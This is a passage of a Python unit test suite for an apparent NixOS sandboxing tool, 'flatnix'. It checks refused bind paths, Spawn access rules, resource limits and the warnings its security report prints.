                self.pkg = {"name": "x"}
                self.spec = {}

        p = P()
        for dest in [
            "$XDG_RUNTIME_DIR/./.flatpak/x",
            "$XDG_RUNTIME_DIR//.dbus-proxy",
            "/run/user/1000/.flatpak/x",
            "/var/run/user/1000/.flatpak",
            "/run/user/1000",
            "~/x/.flatnix",
            "/var/run/host/x",
        ]:
            with self.assertRaises(BuildError, msg=dest):
                p.check_bind("k", {"src": "/tmp/x", "dest": dest, "mode": "rw"})
        self.assertEqual(p.check_bind("k", {"src": "~/./G/", "mode": "rw"})["dest"], "~/G")
        # a source that holds every user's runtime directory (/, /run,
        # /run/user) carries its .flatpak and .dbus-proxy directories, which
        # a bind does not mask, as --filesystem refuses /run and /run/user
        for src in ["/", "//", "/./", "/run", "/run/", "/var/run", "/run/user", "/var/run//user/"]:
            for mode in ("ro", "rw"):
                with self.assertRaises(BuildError, msg=(src, mode)):
                    p.check_bind("k", {"src": src, "dest": "/mnt/host", "mode": mode})
        for src in ["/run/media", "/var/lib/x", "/srv"]:
            self.assertEqual(p.check_bind("k", {"src": src, "dest": "/mnt/x"})["src"], src)
        for fs in ["/var/run/user/1000/.flatpak", "/var/run", "/run//user/1000/./.dbus-proxy"]:
            self.assertIsNotNone(C.refused_filesystem_reason(fs), fs)
        self.assertIsNone(C.refused_filesystem_reason("/run/media"))

    def test_bind_destinations(self):
        """The launcher's test reads the same file (refusal_tests.rs): both
        sides refuse the same destinations."""
        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self):
                self.pkg = {"name": "x"}
                self.spec = {}

        def refused(row):
            bind = {"src": "/srv/src", "mode": "ro"}
            bind.update((k, row[k]) for k in ("src", "dest", "mode") if k in row)
            try:
                P().check_bind("k", bind)
            except BuildError:
                return True
            return False

        with open(BIND_DESTINATIONS) as f:
            table = json.load(f)
        self.assertTrue(table["refused"] and table["accepted"])
        for row in table["refused"]:
            with self.subTest(row):
                self.assertEqual(refused(row), not row.get("buildAccepts", False))
        for row in table["accepted"]:
            with self.subTest(row):
                self.assertFalse(refused(row))

    def test_spawn_access(self):
        from types import SimpleNamespace

        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self, entries, default):
                self.entries = entries
                self.spec = {"profileDefaults": {"options": {"spawn": default}}}

            def override_entries(self, g):
                return self.entries

        g = SimpleNamespace(app_id="org.x.A")
        steam = SimpleNamespace(app_id="com.valvesoftware.Steam")
        # appId entry first, then pname; the pname-keyed value wins
        # (architecture.md 5.9), an unset one falls back to the other
        self.assertEqual(
            P([("org.x.A", {"spawn": None}), ("a", {"spawn": "all"})], "none").spawn_access(g),
            "all",
        )
        self.assertEqual(
            P([("org.x.A", {"spawn": "sandbox"}), ("a", {"spawn": "all"})], "none").spawn_access(g),
            "all",
        )
        self.assertEqual(
            P([("org.x.A", {"spawn": "sandbox"}), ("a", {"spawn": None})], "none").spawn_access(g),
            "sandbox",
        )
        self.assertEqual(P([], "none").spawn_access(g), "none")
        self.assertIsNone(P([], None).spawn_access(g))
        # no per-app-ID value (rule 1): an app that relaunches itself
        # (pressure-vessel) gets the global default like any other until
        # apps.<name>.spawn says otherwise
        self.assertEqual(P([], "sandbox").spawn_access(steam), "sandbox")
        self.assertEqual(P([], "none").spawn_access(steam), "none")
        self.assertEqual(P([("steam", {"spawn": "all"})], "sandbox").spawn_access(steam), "all")
        # the report marks only per-app access while Spawn is off
        self.assertTrue(P([("steam", {"spawn": "all"})], "sandbox").spawn_access_per_app(steam))
        pname_none = P([("org.x.A", {"spawn": None}), ("a", {"spawn": "none"})], "all")
        self.assertTrue(pname_none.spawn_access_per_app(g))
        self.assertFalse(P([("org.x.A", {"spawn": None})], "sandbox").spawn_access_per_app(g))
        self.assertFalse(P([], "sandbox").spawn_access_per_app(steam))
        with self.assertRaises(BuildError):
            P([("a", {"spawn": "host"})], "none").spawn_access(g)
        with self.assertRaises(BuildError):
            P([], "everything").spawn_access(g)

    def test_dconf_opt_in(self):
        # security-tradeoffs.md 4.17: off unless
        # security.flatnix.dconf.enable sets it
        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self, options):
                self.spec = {"profileDefaults": {"options": options}}

        self.assertFalse(P({}).dconf())
        self.assertFalse(P({"dconf": None}).dconf())
        self.assertFalse(P({"dconf": False}).dconf())
        self.assertTrue(P({"dconf": True}).dconf())
        with self.assertRaises(BuildError):
            P({"dconf": "yes"}).dconf()

    def test_limits_option(self):
        # docs/configuration.md, "Resource limits":
        # opt-in only; limits merge field by field (app ID entry, then
        # package name entry), sizes become bytes, bad values are refused
        from types import SimpleNamespace

        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self, entries):
                self.entries = entries
                self.spec = {"profileDefaults": {"options": {}}}

            def override_entries(self, g):
                return self.entries

        g = SimpleNamespace(app_id="org.x.A")
        self.assertEqual(P([]).limits(g), {})
        self.assertEqual(P([("a", {"limits": {}})]).limits(g), {})
        self.assertEqual(
            P([("a", {"limits": {"memoryMax": None, "tasksMax": 64}})]).limits(g), {"tasksMax": 64}
        )
        self.assertEqual(
            P(
                [
                    ("org.x.A", {"limits": {"memoryMax": "2G", "cpuQuota": 50}}),
                    ("a", {"limits": {"cpuQuota": 150, "ioWeight": 20}}),
                ]
            ).limits(g),
            {"memoryMax": 2 << 30, "cpuQuota": 150, "ioWeight": 20},
        )
        self.assertEqual(
            P([("a", {"limits": {"memoryMax": 1 << 20}})]).limits(g), {"memoryMax": 1 << 20}
        )
        for bad in (
            {"memoryMax": "2 G"},
            {"memoryMax": "2g"},
            {"memoryMax": "512K"},
            {"memoryMax": 0},
            {"cpuQuota": 0},
            {"cpuQuota": 200000},
            {"ioWeight": 10001},
            {"tasksMax": True},
            {"tasksMax": "10"},
            {"cpuWeight": 10},
        ):
            with self.assertRaises(BuildError, msg=repr(bad)):
                P([("a", {"limits": bad})]).limits(g)

    def test_report_io_uring(self):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("ioUring", GROUP_KEYS)
        g = {"appId": "org.x.A", "method": "flathub", "source": "flathub"}
        row = {"package": "a-1", "decision": "wrapped", "reason": None}
        text = "\n".join(_row_lines(row | {"groups": [g | {"ioUring": "deny"}]}))
        self.assertIn("NOTE: io_uring denied (hardening.ioUring = deny)", text)
        for off in (g, g | {"ioUring": "allow"}, g | {"ioUring": None}):
            self.assertNotIn("io_uring", "\n".join(_row_lines(row | {"groups": [off]})))

    def test_report_ephemeral_and_limits(self):
        # docs/configuration.md, "Ephemeral runs" and "Resource limits":
        # a NOTE under the group when either is set; nothing otherwise
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("ephemeral", GROUP_KEYS)
        self.assertIn("limits", GROUP_KEYS)
        g = {"appId": "org.x.A", "method": "flathub", "source": "flathub"}
        row = {"package": "a-1", "pname": "a", "decision": "wrapped", "reason": None}
        text = "\n".join(_row_lines(row | {"groups": [g | {"ephemeral": True}]}))
        self.assertIn("NOTE: ephemeral (apps.a.ephemeral): ~/.var/app/org.x.A", text)
        limits = {"memoryMax": 2 << 30, "cpuQuota": 150, "ioWeight": 20, "tasksMax": 512}
        text = "\n".join(_row_lines(row | {"groups": [g | {"limits": limits}]}))
        self.assertIn(
            "NOTE: resource limits (apps.a.limits): memoryMax=2G cpuQuota=150%"
            " ioWeight=20 tasksMax=512",
            text,
        )
        text = "\n".join(_row_lines(row | {"groups": [g | {"limits": {"memoryMax": 1536 << 20}}]}))
        self.assertIn("memoryMax=1536M", text)
        for off in (
            g,
            g | {"ephemeral": False, "limits": None},
            g | {"limits": {}},
            g | {"ephemeral": True, "limits": limits, "passthrough": "excluded"},
        ):
            text = "\n".join(_row_lines(row | {"groups": [off]}))
            self.assertNotIn("ephemeral", text)
            self.assertNotIn("resource limits", text)

    def test_report_dynamic_launcher(self):
        from flatnix_mkprofile.cli import _row_lines

        g = {"appId": "org.x.A", "method": "flathub", "source": "flathub"}
        row = {"package": "a-1", "pname": "a", "decision": "wrapped", "reason": None}
        text = "\n".join(_row_lines(row | {"groups": [g | {"dynamicLauncher": True}]}))
        # every Flatpak app reaches the portal: a NOTE
        self.assertIn("NOTE: DynamicLauncher portal reachable (apps.a.dynamicLauncher)", text)
        for off in (g, g | {"dynamicLauncher": False}, g | {"dynamicLauncher": None}):
            self.assertNotIn("DynamicLauncher", "\n".join(_row_lines(row | {"groups": [off]})))

    def test_report_dynamic_launcher_shim_off(self):
        # docs/security-tradeoffs.md 3.1: while the module's `flatpak` shim
        # does not serve flatnix apps, the single DynamicLauncher CHECK line
        # says that the launchers do not start or start a same-ID Flatpak:
        # a CHECK then, else the NOTE of what Flatpak allows as well.
        # One line: vm-background counts the lines that name the portal.
        from flatnix_mkprofile.cli import _row_lines, concrete_key, dynamic_launcher_check

        base = (
            "NOTE: DynamicLauncher portal reachable (apps.<name>.dynamicLauncher):"
            " the app can add launchers to the menu"
        )
        check = "CHECK" + base[len("NOTE") :]
        ext = (
            ". The flatpak shim is off: the launchers it installs do not start,"
            " or start a Flatpak of the same ID (flatpakShim.enable)"
        )
        g = {"appId": "org.x.A", "method": "flathub", "source": "flathub", "dynamicLauncher": True}
        row = {"package": "a-1", "decision": "wrapped", "reason": None, "groups": [g]}
        lines = [ln for ln in _row_lines(row, None, {"active": False}) if "DynamicLauncher" in ln]
        self.assertEqual(len(lines), 1, lines)
        self.assertIn(concrete_key(check + ext, '"org.x.A"'), lines[0])
        self.assertEqual(dynamic_launcher_check(g, {"active": False}), check + ext)
        # the shim serves flatnix apps, or the report does not know: unchanged
        for shim in ({"active": True}, None, {}):
            self.assertEqual(dynamic_launcher_check(g, shim), base, shim)
            text = "\n".join(_row_lines(row, None, shim))
            self.assertIn(concrete_key(base, '"org.x.A"'), text)
            self.assertNotIn("flatpak shim is off", text)
        # no opt-in, or a pass-through group: no line, shim off or not
        for other in (g | {"dynamicLauncher": False}, g | {"passthrough": "excluded"}):
            self.assertIsNone(dynamic_launcher_check(other, {"active": False}))

    def test_report_spawn_off(self):
        # docs/spawn.md 2.4: groups that ask for Spawn get a CHECK when the
        # module has not wired it; nothing when it is on or not asked for.
        from flatnix_mkprofile.cli import spawn_off_check

        off = {"available": False, "status": "off (Flatpak enabled, see warning)"}
        on = {"available": True, "status": "on (flatnix-flatpak-portal.service)"}
        g = {"appId": "org.x.A", "spawn": "sandbox", "spawnPerApp": True}
        msg = spawn_off_check(g, off)
        self.assertTrue(msg.startswith("CHECK: Spawn access sandbox"), msg)
        self.assertIn("off (Flatpak enabled, see warning)", msg)
        self.assertIsNotNone(spawn_off_check(g | {"spawn": "all"}, off))
        self.assertIsNone(spawn_off_check(g, on))
        self.assertIsNone(spawn_off_check(g, None))
        self.assertIsNone(spawn_off_check(g | {"spawn": "none"}, off))
        self.assertIsNone(spawn_off_check(g | {"spawn": None}, off))
        self.assertIsNone(spawn_off_check(g | {"passthrough": "excluded"}, off))
        # only from spawn.defaultAccess: covered by the Spawn line and warning
        self.assertIsNone(spawn_off_check(g | {"spawnPerApp": False}, off))
        self.assertIsNone(spawn_off_check({"appId": "org.x.A", "spawn": "all"}, off))

    def test_report_spawn_access(self):
        # security-tradeoffs.md 3.3, docs/spawn.md 5.1: with Spawn on, a CHECK
        # on each app whose apps.<name>.spawn grants relaunches, and one on
        # Spawn next to allowUserNamespaces (pid-joining requests refused,
        # 5.8); nothing for access from spawn.defaultAccess alone, zypak,
        # `none`, passthrough groups or Spawn off.
        from flatnix_mkprofile.cli import _row_lines, spawn_access_checks

        on = {"available": True, "status": "on (flatnix-flatpak-portal.service)"}
        off = {"available": False, "status": "off (Flatpak enabled, see warning)"}
        # the same as Flatpak's Spawn: a NOTE
        relaunch = "NOTE: Spawn access all (apps.<name>.spawn)"
        pids = "CHECK: Spawn with allowUserNamespaces"

        def has(lines, prefix):
            return [x for x in lines if x.startswith(prefix)]

        g = {"appId": "com.valvesoftware.Steam", "spawn": "all", "spawnPerApp": True}
        # (a) per-app `all`: the relaunch CHECK, also without module data
        for s in (on, None):
            lines = spawn_access_checks(g, s)
            self.assertEqual(len(has(lines, relaunch)), 1, lines)
            self.assertIn("unconfined copy", lines[0])
            self.assertFalse(has(lines, pids), lines)
        # (b) `all` from spawn.defaultAccess: the header names it, not each app
        self.assertEqual(spawn_access_checks(g | {"spawnPerApp": False}, on), [])
        self.assertEqual(spawn_access_checks({"appId": "org.x.A", "spawn": "all"}, on), [])
        # (c) zypak (raised to sandbox; the group's own value is the
        # pre-raise one), sandbox, none and no access: no Spawn CHECK
        zypak = {"appId": "org.x.B", "spawn": None, "spawnPerApp": False, "innerSandbox": "zypak"}
        self.assertEqual(spawn_access_checks(zypak, on), [])
        self.assertEqual(
            spawn_access_checks(zypak | {"spawn": "sandbox", "spawnPerApp": True}, on), []
        )
        for v in ("sandbox", "none", None):
            self.assertEqual(spawn_access_checks(g | {"spawn": v}, on), [], v)
        # (d) Spawn next to allowUserNamespaces: the pid-namespace CHECK,
        # whether the access is per app or the default
        for v, per_app in (("all", True), ("sandbox", True), ("sandbox", False), ("all", False)):
            lines = spawn_access_checks(
                g | {"spawn": v, "spawnPerApp": per_app, "userNamespaces": True}, on
            )
            self.assertEqual(len(has(lines, pids)), 1, (v, per_app, lines))
            self.assertIn("SHARE_PIDS", has(lines, pids)[0])
            self.assertEqual(len(has(lines, relaunch)), int(v == "all" and per_app), lines)
        # (e) no Spawn access: requests are refused anyway, no CHECK
        for v in ("none", None):
            self.assertEqual(spawn_access_checks(g | {"spawn": v, "userNamespaces": True}, on), [])
        # (f) passthrough groups run unsandboxed: no Spawn lines
        self.assertEqual(
            spawn_access_checks(g | {"userNamespaces": True, "passthrough": "excluded"}, on), []
        )
        # (g) Spawn off: only spawn_off_check's line, through the row
        row = {
            "package": "steam",
            "decision": "wrapped",
            "reason": "flathub",
            "unwrappedBins": [],
            "groups": [
                g
                | {
                    "userNamespaces": True,
                    "method": "flathub",
                    "source": "flathub",
                    "desktopFiles": [],
                    "bins": ["steam"],
                }
            ],
        }
        self.assertEqual(spawn_access_checks(row["groups"][0], off), [])
        text = "\n".join(_row_lines(row, off))
        self.assertIn("CHECK: Spawn access all but Spawn is off", text)
        self.assertNotIn(relaunch, text)
        self.assertNotIn(pids, text)
        text = "\n".join(_row_lines(row, on))
        self.assertIn('NOTE: Spawn access all (apps."com.valvesoftware.Steam".spawn)', text)
        self.assertIn(pids, text)
        self.assertNotIn("but Spawn is", text)

    def test_report_spawn_header(self):
        # docs/spawn.md 2.4, 5.1: the report's first line names the Spawn
        # status, and the default access when it is not `none`.
        from flatnix_mkprofile.cli import spawn_header

        on = {"available": True, "status": "on (flatnix-flatpak-portal.service)"}
        label = "Spawn (apps starting sandboxed helper processes)"
        self.assertEqual(spawn_header(on), label + ": on (flatnix-flatpak-portal.service)")
        self.assertEqual(spawn_header(on | {"defaultAccess": "none"}), spawn_header(on))
        self.assertEqual(
            spawn_header(on | {"defaultAccess": "all"}),
            label + ": on (flatnix-flatpak-portal.service), default access all"
            " (every app without apps.<name>.spawn)",
        )
        self.assertIn("default access sandbox", spawn_header(on | {"defaultAccess": "sandbox"}))
        self.assertEqual(spawn_header({"available": False}), label + ": off")
        self.assertEqual(spawn_header({"available": True}), label + ": on")

    def test_report_cves_line(self):
        # docs/cves.md: with security.flatnix.cves.enable the report says
        # that `flatnix cves` exists, in the header; never any finding.
        # Without it the report is unchanged.
        from flatnix_mkprofile.cli import cves_lines, report_text

        self.assertEqual(cves_lines(None), [])
        self.assertEqual(cves_lines({}), [])
        (line,) = cves_lines({"command": "flatnix cves"})
        self.assertTrue(line.startswith("CVEs: `flatnix cves` lists "), line)
        self.assertIn("docs/cves.md", line)
        off = report_text([])
        on = report_text([], cves={"command": "flatnix cves"})
        self.assertNotIn("flatnix cves", off)
        # after the summary and the Likely not to start line
        self.assertEqual(on.splitlines()[2:4], [line, ""])
        self.assertEqual(on.splitlines()[:2] + on.splitlines()[3:], off.splitlines())

    def test_landlock_kernel_report(self):
        """security-tradeoffs.md 1.2: the NixOS module passes a configured
        kernel older than 6.12 (no Landlock ABI 6) to the report only; the
        report then starts with one host-level CHECK and records it in
        report.json. Without the flag there is no such line."""
        from flatnix_mkprofile.cli import cmd_report

        def run(host, spawn=None):
            with tempfile.TemporaryDirectory() as d:
                out = os.path.join(d, "out")
                attrs = os.path.join(d, "attrs.json")
                flatnix = {"report": [], "spawn": spawn, "database": None, "sections": []}
                if host is not None:
                    flatnix["host"] = host
                with open(attrs, "w", encoding="utf-8") as f:
                    json.dump({"flatnix": flatnix, "outputs": {"out": out}}, f)
                old = os.environ.get("NIX_ATTRS_JSON_FILE")
                os.environ["NIX_ATTRS_JSON_FILE"] = attrs
                try:
                    cmd_report([])
                finally:
                    if old is None:
                        del os.environ["NIX_ATTRS_JSON_FILE"]
                    else:
                        os.environ["NIX_ATTRS_JSON_FILE"] = old
                with open(os.path.join(out, "report.txt"), encoding="utf-8") as f:
                    txt = f.read()
                with open(os.path.join(out, "report.json"), encoding="utf-8") as f:
                    rep = json.load(f)
                return txt, rep

        txt, rep = run({"landlockOldKernel": "6.6.164"})
        lines = [ln for ln in report_entries(txt) if "configured kernel" in ln]
        self.assertEqual(len(lines), 1, txt)
        self.assertTrue(
            lines[0].startswith("CHECK: configured kernel 6.6.164 is older than 6.12:"), lines[0]
        )
        self.assertIn("abstract unix sockets", lines[0])
        self.assertEqual(report_entries(txt)[2], lines[0])
        self.assertEqual(rep["host"], {"landlockOldKernel": "6.6.164"})
        for host in (None, {}, {"landlockOldKernel": None}):
            txt, rep = run(host)
            self.assertNotIn("configured kernel", txt, host)
        # the summary, the Likely not to start line, the Spawn line
        # (interfaces.md 5.4), the host CHECK, then one blank line before
        # the apps
        txt, _rep = run({"landlockOldKernel": "6.6.164"}, spawn={"status": "on"})
        head = report_entries(txt)
        self.assertTrue(head[0].startswith("Summary: "), head)
        self.assertEqual(head[1], "Likely not to start: none", head)
        self.assertTrue(head[2].startswith("Spawn (apps starting"), head)
        self.assertTrue(head[3].startswith("CHECK: configured kernel 6.6.164"), head)
        self.assertEqual(head[4], "", head)
        # without Spawn and without a database, the blank line still follows
        txt, _rep = run({"landlockOldKernel": "6.6.164"})
        self.assertEqual(report_entries(txt)[3:4], [""], txt)

    def test_package_opt_outs_report(self):
        """security-tradeoffs.md 5.1, 5.6: what a package's own attributes
        leave unsandboxed is marked CHECK. A package that opts itself out
        (passthru.flatnixSkip) gets a CHECK on its row unless the modules
        mark it as acknowledged (exclude) or as flatnix's own
        (selfOptOut false); the desktop components section header starts
        with CHECK."""
        from unittest import mock

        from flatnix_mkprofile import cli as CLI

        def run(entries, rows=None):
            with tempfile.TemporaryDirectory() as d:
                out = os.path.join(d, "out")
                attrs = os.path.join(d, "attrs.json")
                flatnix = {"report": entries, "spawn": None, "database": None, "sections": []}
                with open(attrs, "w", encoding="utf-8") as f:
                    json.dump({"flatnix": flatnix, "outputs": {"out": out}}, f)
                old = os.environ.get("NIX_ATTRS_JSON_FILE")
                os.environ["NIX_ATTRS_JSON_FILE"] = attrs
                try:
                    if rows is None:
                        CLI.cmd_report([])
                    else:
                        with mock.patch.object(CLI, "_report_row", side_effect=rows):
                            CLI.cmd_report([])
                finally:
                    if old is None:
                        del os.environ["NIX_ATTRS_JSON_FILE"]
                    else:
                        os.environ["NIX_ATTRS_JSON_FILE"] = old
                with open(os.path.join(out, "report.txt"), encoding="utf-8") as f:
                    return f.read()

        def skip(name, opt_out):
            e = {"name": name, "pname": name.rsplit("-", 1)[0], "evalReason": "flatnixSkip"}
            e["spec"] = None
            if opt_out is not None:
                e["selfOptOut"] = opt_out
            return e

        check = (
            "    (CHECK: opts itself out of sandboxing (passthru.flatnixSkip)."
            " List it in exclude to acknowledge)"
        )
        txt = run([skip("evil-1.0", True), skip("flatnix-migrate-1", False), skip("old-2", None)])
        lines = txt.splitlines()
        i = next(n for n, x in enumerate(lines) if x.startswith("evil-1.0 "))
        self.assertEqual(lines[i + 1], check, txt)
        self.assertEqual(txt.count("opts itself out"), 1, txt)

        comp = {
            "package": "fake-bar-1.0",
            "pname": "fake-bar",
            "decision": "passthrough",
            "reason": "desktop-component",
            "groups": [],
            "unwrappedBins": [],
            "unsandboxedGui": [],
            "chromiumSandbox": [],
            "desktopComponents": [{"owner": "fake-bar-1.0", "evidence": ["layer-shell"]}],
            "desktopComponentsMode": "unsandboxed",
        }
        txt = run([{"name": "fake-bar-1.0", "spec": {}}], rows=[comp])
        lines = txt.splitlines()
        head = [i for i, x in enumerate(lines) if "Unsandboxed: desktop components" in x]
        self.assertEqual(len(head), 1, txt)
        self.assertEqual(lines[head[0]], "=== CHECK: Unsandboxed: desktop components ===")
        self.assertTrue(lines[head[0] + 1].startswith("(package-declared signals."), lines)

        # the default (desktopComponents = "sandboxed"): sandboxed, in a
        # CHECK section of its own that says how to exempt it
        sbx = dict(
            comp,
            decision="wrapped",
            reason=None,
            desktopComponents=[
                {
                    "owner": "fake-bar-1.0",
                    "pname": "fake-bar",
                    "evidence": ["layer-shell"],
                    "sandboxed": True,
                }
            ],
            desktopComponentsMode="sandboxed",
        )
        txt = run([{"name": "fake-bar-1.0", "spec": {}}], rows=[sbx])
        lines = txt.splitlines()
        self.assertNotIn("Unsandboxed: desktop components", txt)
        head = lines.index("=== CHECK: Sandboxed: desktop components ===")
        self.assertTrue(lines[head + 1].startswith("(package-declared signals"), lines)
        self.assertIn('exempt: exclude = [ "fake-bar" ]', "\n".join(lines[head:]))
        self.assertIn(
            "CHECK: desktop component fake-bar-1.0 is SANDBOXED (desktopComponents = sandboxed)",
            txt,
        )
        # extraPackagesToWrap under "unsandboxed": the user forced it, no hint
        forced = dict(sbx, desktopComponentsMode="unsandboxed")
        txt = run([{"name": "fake-bar-1.0", "spec": {}}], rows=[forced])
        self.assertNotIn("Sandboxed: desktop components", txt)
        self.assertIn("is SANDBOXED (extraPackagesToWrap)", txt)
        self.assertNotIn("exclude = [", txt)

    def test_component_mode(self):
        """desktopComponents: "sandboxed" when the spec does not say (the
        default), "report-only" is its deprecated name and warns, anything
        else is refused."""
        import contextlib
        import io

        from flatnix_mkprofile.wrap import BuildError, component_mode

        self.assertEqual(component_mode({}), "sandboxed")
        self.assertEqual(component_mode({"desktopComponents": None}), "sandboxed")
        self.assertEqual(component_mode({"desktopComponents": "sandboxed"}), "sandboxed")
        self.assertEqual(component_mode({"desktopComponents": "unsandboxed"}), "unsandboxed")
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            self.assertEqual(component_mode({"desktopComponents": "report-only"}), "sandboxed")
        self.assertIn('desktopComponents = "report-only" is deprecated', err.getvalue())
        with self.assertRaises(BuildError):
            component_mode({"desktopComponents": "sometimes"})

    def test_exempt_name(self):
        from flatnix_mkprofile.cli import exempt_name

        self.assertEqual(exempt_name("fake-bar-1.0"), "fake-bar")
        self.assertEqual(exempt_name("waybar-0.12.0"), "waybar")
        self.assertEqual(exempt_name("swaync"), "swaync")

    def test_user_namespaces_opt_in(self):
        # docs/apps.md, "Firefox-based browsers":
        # apps.<name>.allowUserNamespaces, by app ID or package name key;
        # nothing sets it on its own (a Gecko engine alone does not), and it
        # excludes zypak.
        from types import SimpleNamespace

        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self, entries, inner=None, gecko=False):
                self.entries = entries
                self.mode = "wrap"
                self.policy = "strict"
                self._inner = inner
                self._gecko = gecko

            def override_entries(self, g):
                return self.entries

            def inner_sandbox_policy(self, g):
                return self._inner

            def is_gecko(self, g):
                return self._gecko

            def other_bubblewrap(self, g):
                return []

        def group():
            return SimpleNamespace(
                app_id="org.x.A",
                passthrough=None,
                res={"matched": True, "confirmed": True, "method": "flathub"},
                inner=None,
                gecko=False,
                userns=False,
            )

        g = SimpleNamespace(app_id="org.x.A")
        self.assertFalse(P([]).option(g, "allowUserNamespaces"))
        self.assertFalse(
            P([("org.x.A", {"allowUserNamespaces": False})]).option(g, "allowUserNamespaces")
        )
        self.assertTrue(
            P([("org.x.A", {"allowUserNamespaces": True})]).option(g, "allowUserNamespaces")
        )
        self.assertTrue(
            P(
                [("org.x.A", {"allowUserNamespaces": False}), ("a", {"allowUserNamespaces": True})]
            ).option(g, "allowUserNamespaces")
        )
        # a Gecko app without the option: no user namespaces
        g1 = group()
        P([], gecko=True).check_group_policy(g1)
        self.assertTrue(g1.gecko)
        self.assertFalse(g1.userns)
        g2 = group()
        P([("a", {"allowUserNamespaces": True})], gecko=True).check_group_policy(g2)
        self.assertTrue(g2.userns)
        # with zypak: a build error naming both
        g3 = group()
        with self.assertRaises(BuildError) as cm:
            P(
                [("a", {"allowUserNamespaces": True})],
                inner=("chromium", "program", None, "zypak"),
            ).check_group_policy(g3)
        self.assertIn("allowUserNamespaces", str(cm.exception))
        self.assertIn("zypak", str(cm.exception))
        # chromiumSandbox = "disabled": allowed (nothing uses them, but no conflict)
        g4 = group()
        P(
            [("a", {"allowUserNamespaces": True})], inner=("chromium", "program", None, "disabled")
        ).check_group_policy(g4)
        self.assertTrue(g4.userns)

    def test_report_user_namespaces(self):
        from flatnix_mkprofile.cli import _row_lines

        def row(**g):
            return {
                "package": "app-1",
                "pname": "app",
                "decision": "wrapped",
                "reason": None,
                "groups": [{"appId": "org.x.A", "method": "flathub", "source": "flathub", **g}],
            }

        check = (
            "CHECK: user namespaces allowed (allowUserNamespaces): more kernel attack"
            " surface. Set only for apps that build their own sandbox, e.g. Gecko-based browsers"
        )
        text = "\n".join(_row_lines(row(userNamespaces=True), None))
        self.assertIn(check, text)
        self.assertNotIn("CHECK: user namespaces", "\n".join(_row_lines(row(), None)))
        gecko = "\n".join(_row_lines(row(gecko=True), None))
        self.assertIn("namespaces are unavailable (as on Flathub) unless", gecko)
        self.assertIn("apps.app.allowUserNamespaces", gecko)
        gecko_ns = "\n".join(_row_lines(row(gecko=True, userNamespaces=True), None))
        self.assertIn("with allowUserNamespaces also its chroot", gecko_ns)
        self.assertIn(check, gecko_ns)
        # the identity caveat: named with the grants that reach such a
        # service, and only then
        self.assertNotIn(".flatpak-info", text)
        ident = "\n".join(
            _row_lines(
                row(
                    userNamespaces=True,
                    userNamespacesIdentity=["pulseaudio", "xdg-run/pipewire-0"],
                ),
                None,
            )
        )
        self.assertIn(check, ident)
        self.assertIn("hide or forge its /.flatpak-info", ident)
        self.assertIn("reached through: pulseaudio xdg-run/pipewire-0", ident)
        # the wayland socket: named with its condition in the text only
        wl = "\n".join(
            _row_lines(
                row(userNamespaces=True, userNamespacesIdentity=["pulseaudio", "wayland"]),
                None,
            )
        )
        self.assertIn(
            "reached through: pulseaudio wayland (only without the security context)"
            " (docs/apps.md: Firefox-based browsers)",
            wl,
        )
        # an empty list (e.g. waylandSecurityContext = "require"): no clause
        empty = "\n".join(_row_lines(row(userNamespaces=True, userNamespacesIdentity=[]), None))
        self.assertIn(check, empty)
        self.assertNotIn("With chroot", empty)
        self.assertNotIn("reached through", empty)

    def test_userns_identity_grants(self):
        # generic: from the profile's sockets and filesystems, not the app
        from flatnix_mkprofile.wrap import Plan

        def prof(sockets=(), filesystems=()):
            return {
                "permissions": {
                    "context": {"sockets": list(sockets), "filesystems": list(filesystems)}
                }
            }

        f = Plan.userns_identity_grants
        self.assertEqual(f(None), [])
        self.assertEqual(f(prof(["x11", "fallback-x11", "ssh-auth"], ["home", "xdg-download"])), [])
        self.assertEqual(
            f(prof(["wayland", "pulseaudio", "x11"], ["xdg-run/pipewire-0", "xdg-download:ro"])),
            ["wayland", "pulseaudio", "xdg-run/pipewire-0"],
        )
        self.assertEqual(
            f(prof([], ["host", "xdg-run:ro", "/run/user/1000/pulse:create", "/runx"])),
            ["host", "xdg-run:ro", "/run/user/1000/pulse:create"],
        )
        # host-root binds / under /run/host/root, runtime directory included
        self.assertEqual(f(prof([], ["host-root:ro", "host-os", "host-etc"])), ["host-root:ro"])
        # --nofilesystem: not a grant (the nix-userns:pipewire layer)
        self.assertEqual(f(prof([], ["!xdg-run/pipewire-0"])), [])
        # only grants that are or contain a sound or compositor socket: other
        # paths in the runtime directory or under /run do not count
        excluded = [
            "/run/.heim_org.h5l.kcm-socket",
            "/run/udev:ro",
            "xdg-run/speech-dispatcher:ro",
            "xdg-run/gvfsd",
            "/run/media",
            "xdg-run/discord-ipc-0",
            "xdg-run/gamescope-0",
            "xdg-run/pipewire-0x",
            "xdg-run/pulsex",
            "xdg-run/pulse/native/x",
            "/run/user/1000/bus",
            "/run/user/bus",
            "/run/userx",
            "/runx",
            "/var/runx",
            "/run/pulsex",
            "host-os",
            "host-etc",
            "!xdg-run/pipewire-0",
            "!host",
        ]
        for fs in excluded:
            self.assertEqual(f(prof([], [fs])), [], fs)
        included = [
            "host",
            "host-root:ro",
            "xdg-run",
            "xdg-run:ro",
            "xdg-run/",
            "xdg-run/pipewire-0",
            "xdg-run/pipewire-0:ro",
            "xdg-run/pipewire-0-manager",
            "xdg-run/pulse",
            "xdg-run/pulse:create",
            "xdg-run/pulse/native",
            "/run",
            "/run/",
            "/run/user",
            "/run/user/1000",
            "/run/user/1000/",
            "/run/user/1000/pulse:create",
            "/run/user/1000/pipewire-0",
            "/run/user/1000/wayland-0",
            "/run/pulse",
            "/run/pulse/native",
            "/var/run",
            "/var/run/pulse",
            "/var/run/user/1000/pipewire-0",
            "xdg-run/wayland-0",
            "xdg-run/wayland-1:ro",
        ]
        for fs in included:
            self.assertEqual(f(prof([], [fs])), [fs], fs)
        # the Firefox case (Flathub): sockets plus three unrelated paths
        self.assertEqual(
            f(
                prof(
                    ["x11", "wayland", "pulseaudio", "pcsc", "cups"],
                    [
                        "/run/.heim_org.h5l.kcm-socket",
                        "/run/udev:ro",
